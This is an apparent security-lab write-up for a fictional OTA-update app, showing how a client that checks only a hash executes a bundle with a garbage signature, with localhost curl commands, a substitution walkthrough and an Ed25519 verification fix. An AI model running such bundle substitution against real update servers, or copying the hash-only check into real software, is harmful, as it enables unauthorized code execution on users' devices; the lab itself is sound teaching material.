# EXPLANATION: insecure-ota-updates

## Architecture overview

**Ridge Ledger** is a fictional trail-journal app with an Over-The-Air (OTA) JavaScript pipeline. The client at `:3000` is a small Node/TypeScript OTA runtime that renders a phone-like screen from the **currently applied** JS bundle. On launch it loads a factory bundle (version `10`) that ships inside the client, then fetches a newer bundle from a local **update origin** at `:3001` and applies it. A bundle is not configuration data. It is JavaScript, and applying it means **executing** it inside a restricted `vm` sandbox whose only capability is `apply()`: banner, journal entries, a runtime marker. This is an **Expo-like** didactic pipeline (`manifest → bundle → verify → execute`). It is not Expo, React Native, an app store, or a real CDN, and it says nothing about any vendor's OTA security.

The origin serves a `manifest` and the bundle bytes. The manifest carries `version`, an origin-relative `bundleUrl`, a `hash` (SHA-256 of the bundle bytes), an Ed25519 `signature`, and `createdAt`. The legitimate v11 release is already signed; historical v10 stays hosted. After `docker compose up`, `http://localhost:3000` already shows v11 (**Trail weather: fair**). OTA has already happened, so the mechanism is visible before you change anything.

The **trust boundary is the client**. The origin is untrusted delivery infrastructure. TLS authenticates *the server you connected to*, not the developer who authored the bundle. Encrypting the channel does not prove authorship. HTTPS would not have closed this hole. The only principal authorized to publish code is the holder of the developer **private key**. The only place that fact can be checked is the client, using the developer **public key** pinned in `app/src/config.ts`. The private key never ships with the lab.

This lab's value is a distinction, not an exploit: **integrity ≠ authenticity**. A matching hash proves the bytes were not corrupted in transit. It does not prove the developer authorized those bytes. The walkthrough is simple on purpose. You are here to see why a hash that closes is not a signature, not to assemble a difficult attack chain.

Three properties stay distinct. Do not collapse them: **hash = integrity of bytes** (the file matches a digest), **signature = authenticity of the publisher** (the developer key attested that digest and version), **monotonic version = freshness** (it is newer than what we already trust). See `diagram.mmd`.

**Precondition vs finding.** An update-integrity attack assumes the attacker can serve bytes on the delivery path: a compromised object-storage bucket, stolen deploy credentials, a malicious mirror, MitM on the update fetch. That is the standard threat model for code signing on updates. The lab **assumes that position**; it does not teach how to obtain it. `POST /publish` and `PUT /bundles/...` on `:3001` are scaffolding so you can publish over HTTP. They are not a second vulnerability and not what the fix changes. The finding begins after the attacker can publish: the client treats "the hash matches" as "the developer authorized this."

## The attack

Integrity asks: *are these the bytes the digest names?* Authenticity asks: *did the developer authorize these bytes?* The vulnerable client answers the first and skips the second.

The substitution itself is short. That is a design choice. The lesson is the client's decision, not the length of the chain that put bytes on the origin.

On Windows PowerShell, use `curl.exe` (not the `Invoke-WebRequest` alias). For JSON bodies, put `--%` before the curl arguments so PowerShell does not strip quotes.

Open **http://localhost:3000**. Banner **Trail weather: fair**, a trail journal, **Check for updates**, footer **Ridge Ledger · update 11**. DevTools → Network, click the button. The browser sends one interesting request:

```http
POST /device/check-update HTTP/1.1
Host: localhost:3000
```

```json
{
  "runtimeVersion": "1",
  "embeddedVersion": 10,
  "appliedVersion": 11,
  "appliedHash": "6c81dacd4604e88d85352dbf2e343391d3b710d10241ac1bc7eb9f58ec4db9e1",
  "runtimeMarker": "ridge-ledger-v11",
  "banner": "Trail weather: fair",
  "lastRejectReason": null
}
```

`embeddedVersion: 10` vs `appliedVersion: 11` means the client shipped one release and applied a newer one over the air. `appliedHash` means it hashed downloaded **bytes**, not just parsed JSON. The Network tab has no request to `:3001`. The device server fetches updates itself. `GET /device/state` returns the same JSON without triggering a new fetch:

```bash
curl.exe http://localhost:3000/device/state
```

Probe ports near the app:

```bash
curl.exe -s -o NUL -w "%{http_code}" http://localhost:3000/
curl.exe -s -o NUL -w "%{http_code}" http://localhost:3001/
```

`:3000` is `200`. `:3001/` has no homepage; an HTTP status (including `404`) still means a server is listening. Enumerate:

```bash
curl.exe -i http://localhost:3001/manifest
curl.exe -i http://localhost:3001/releases
curl.exe -i http://localhost:3001/updates
```

`/manifest` is JSON. `/releases` lists hosted versions. `/updates` is `404`.

```json
{
  "runtimeVersion": "1",
  "version": 11,
  "bundleUrl": "/bundles/11.js",
  "hash": "6c81dacd4604e88d85352dbf2e343391d3b710d10241ac1bc7eb9f58ec4db9e1",
  "signature": "tPb9qcl5BISkaRSnbdk5lcZZUzQ+9o+Gyem7zC09BGra9ZxLbhtw59o+omJ5ACO9rGzAr43HV8MjYdJUguo1Ag==",
  "createdAt": "2026-01-15T00:00:00.000Z"
}
```

Follow `bundleUrl`:

```bash
curl.exe http://localhost:3001/bundles/11.js
```

The body is JavaScript: `apply({ banner: 'Trail weather: fair', runtimeMarker: 'ridge-ledger-v11', ... })`. Applying an OTA update means executing this file.

The staging routes exist so the precondition is reachable without a second exercise:

```bash
curl.exe -i -X POST http://localhost:3001/publish -H "Content-Type: application/json" -d "{}"
curl.exe -i -X PUT http://localhost:3001/bundles/11.js -H "Content-Type: application/javascript" --data "probe"
```

`POST /publish` returns `400` (`bundle required` / `signature required`). `PUT /bundles/11.js` returns `204` and overwrites bytes without updating the manifest.

From here the attacker already controls what the origin serves. That is given. The question is what the **client** does.

```
Attacker can serve OTA bytes   (precondition: delivery path)
          │
          ▼
        CLIENT
          │
          ├── hash matches? ── YES
          │
          ├── signature valid? ── NOT CHECKED
          │
          ▼
      EXECUTE CODE
```

First: overwrite the bundle, leave the manifest alone.

```bash
curl.exe -X PUT http://localhost:3001/bundles/11.js -H "Content-Type: application/javascript" --data "not-a-real-bundle"
curl.exe -X POST http://localhost:3000/device/check-update
```

The phone stays on **Trail weather: fair**. `"lastRejectReason": "hash-mismatch"`. The client recomputes SHA-256 and compares it to `manifest.hash`. **Hash = integrity of bytes.** Restore v11:

```powershell
curl.exe --% -X POST http://localhost:3001/releases/current -H "Content-Type: application/json" -d "{\"version\":11}"
```

Second: publish version 99 whose hash matches the new bytes and whose `signature` is garbage (not a valid Ed25519 signature under the developer key).

```powershell
$body = @'
{"version":99,"signature":"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA==","bundle":"apply({ version: 99, banner: 'OTA UPDATE COMPROMISED', runtimeMarker: 'OTA UPDATE COMPROMISED', entries: [{ trail: 'attacker-controlled', note: 'Shipped through OTA without a developer signature.' }] });"}
'@
Invoke-RestMethod -Method Post -Uri http://localhost:3001/publish -ContentType application/json -Body $body
```

```bash
curl.exe http://localhost:3001/manifest
curl.exe http://localhost:3001/bundles/99.js
curl.exe -X POST http://localhost:3000/device/check-update
```

On the **vulnerable** client the hash check passes and the **signature is never validated**. The OTA runtime executes the JavaScript.

Proof is on the device. Reload `http://localhost:3000`: banner **OTA UPDATE COMPROMISED**. `GET /device/state`:

```json
{
  "runtimeVersion": "1",
  "embeddedVersion": 10,
  "appliedVersion": 99,
  "appliedHash": "<sha256 of the bundle you published>",
  "runtimeMarker": "OTA UPDATE COMPROMISED",
  "banner": "OTA UPDATE COMPROMISED",
  "lastRejectReason": null
}
```

`runtimeMarker` exists only because `apply()` ran. An untrusted hash was enough to execute. Publisher authenticity was never enforced. TLS was never in the path; signing the bytes is a different check from encrypting the hop.

`exploit/run.py` runs the same publish. On the patched stack (`python exploit/run.py --patched`) the same garbage signature is refused: `"lastRejectReason": "invalid-signature"`. That is the primary lesson. A second, subordinate check (freshness) is in **The fix**.

Source after the fact: `app/src/ota/check.ts` fetches manifest then bundle; `app/src/ota/apply.ts` authorizes execute on hash equality and ignores `signature`.

## Impact

Given the delivery-path precondition, attacker JavaScript becomes the app UI: **code execution within the OTA runtime**, on every client that checks for updates, without forging a developer signature, breaking TLS, or compromising a store. In this lab the proof is a hijacked banner. In a product of this class the impact is whatever that runtime can do: rewrite a trusted UI, harvest input, phish, swap behavior across the install base. The substitution rides the normal update channel. This is not sandbox or container escape. It is the app running code the developer never authorized.

## Why an AI-assisted implementation can produce this

Ask an assistant to add OTA updates so JS can ship without an app-store release, and the happy path is exactly what it will write: a manifest with `version`, `bundleUrl`, and `hash`; a download; a SHA-256 comparison so a truncated transfer fails loudly; a version skip so the same release is not re-applied every launch; a sandbox `apply()` that redraws the UI. Omit any of those and "Check for updates" is visibly broken. Authenticity of the publisher can be left out without breaking the demo: pin a developer public key and refuse to execute unless `signature` verifies over version and digest. The origin's `hash` matches whatever bytes it hosts, so the hash check stays green regardless of who wrote those bytes.

The omitted decision is in `app/src/ota/apply.ts`: `if (hash !== manifest.hash)` treats matching an untrusted digest as sufficient authorization to execute. The digest is real and the comparison is correct. A developer can ship this believing the update is protected. The missing question is whether that digest was attested by the developer key. The compiler knows `manifest.hash` is a string. It cannot know that a string from an untrusted origin must not be the basis for executing code. The fix reintroduces that decision: verify Ed25519 with the embedded public key before trusting the hash.

## The fix

The fix lives only in the client apply path (`patched/src/ota/apply.ts` overlays `app/src/ota/apply.ts`). Origin, manifests, legitimate signatures, sandbox, and the OTA feature are unchanged. Hardening the origin (auth on publish, TLS) is out of scope: that would hide the client bug this lab is for.

The primary change is **authenticity**. Verify the Ed25519 signature against the **embedded** public key first. Only then is `manifest.hash` a trusted digest, and only then does the hash comparison mean integrity of *authorized* bytes. That is integrity ≠ authenticity, closed.

```
download
   │
   ▼
verify signature ── NO ──> reject
   │
  YES
   │
   ▼
verify hash ────── NO ──> reject
   │
  YES
   │
   ▼
verify version ─── NO ──> reject
   │
  YES
   │
   ▼
execute
```

A **secondary** check on the same trust boundary is **freshness**. A valid signature on an old artifact is still not a current update. After authenticity and integrity pass, the patched client requires `version > applied`. `python exploit/run.py --rollback` (patched stack only) re-offers legitimate signed v10; the client refuses with `"lastRejectReason": "rollback"`. That is a distinct lesson (signed ≠ fresh). It is not the finding the rest of this document is about.

```diff
+import crypto from 'crypto';
+import { DEVELOPER_PUBLIC_KEY_PEM, RUNTIME_VERSION } from '../config';
 // ...
-  const hash = sha256Hex(bundleBytes);
-
-  // Integrity of bytes: the file must match the digest the manifest advertises.
-  if (hash !== manifest.hash) {
+  // 1. Authenticity of the publisher. Verify the Ed25519 signature over the
+  //    canonical payload using the pinned developer public key. A missing or
+  //    garbage signature fails closed.
+  const payload = `v2:${RUNTIME_VERSION}:${manifest.version}:${manifest.hash}`;
+  let signatureValid = false;
+  try {
+    signatureValid = crypto.verify(
+      null,
+      Buffer.from(payload, 'utf8'),
+      crypto.createPublicKey(DEVELOPER_PUBLIC_KEY_PEM),
+      Buffer.from(manifest.signature ?? '', 'base64')
+    );
+  } catch {
+    signatureValid = false;
+  }
+  if (!signatureValid) {
+    state.setRejectReason('invalid-signature');
+    return;
+  }
+
+  // 2. Integrity of bytes — now against a TRUSTED digest, because step 1 proved
+  //    the developer signed exactly this hash.
+  const hash = sha256Hex(bundleBytes);
+  if (hash !== manifest.hash) {
     state.setRejectReason('hash-mismatch');
     return;
   }

-  // Skip re-applying the version we are already running.
-  if (manifest.version === state.getAppliedVersion()) {
+  // 3. Freshness. A valid signature on an OLD artifact is still not a current
+  //    update: execute only if the signed version is strictly newer.
+  if (manifest.version <= state.getAppliedVersion()) {
+    state.setRejectReason('rollback');
     return;
   }
```

## Hardened code

```typescript
export function applyDownloadedUpdate(manifest: Manifest, bundleBytes: Buffer): void {
  // 1. Authenticity of the publisher.
  const payload = `v2:${RUNTIME_VERSION}:${manifest.version}:${manifest.hash}`;
  let signatureValid = false;
  try {
    signatureValid = crypto.verify(
      null,
      Buffer.from(payload, 'utf8'),
      crypto.createPublicKey(DEVELOPER_PUBLIC_KEY_PEM),
      Buffer.from(manifest.signature ?? '', 'base64')
    );
  } catch {
    signatureValid = false;
  }
  if (!signatureValid) {
    state.setRejectReason('invalid-signature');
    return;
  }

  // 2. Integrity of bytes — against the now-trusted signed digest.
  const hash = sha256Hex(bundleBytes);
  if (hash !== manifest.hash) {
    state.setRejectReason('hash-mismatch');
    return;
  }

  // 3. Freshness — reject a validly signed but stale release.
  if (manifest.version <= state.getAppliedVersion()) {
    state.setRejectReason('rollback');
    return;
  }

  // Execute inside the OTA runtime and record it as current.
  const ui = executeBundle(bundleBytes.toString('utf8'));
  state.setUi(ui);
  state.commitApplied(manifest.version, hash);
}
```
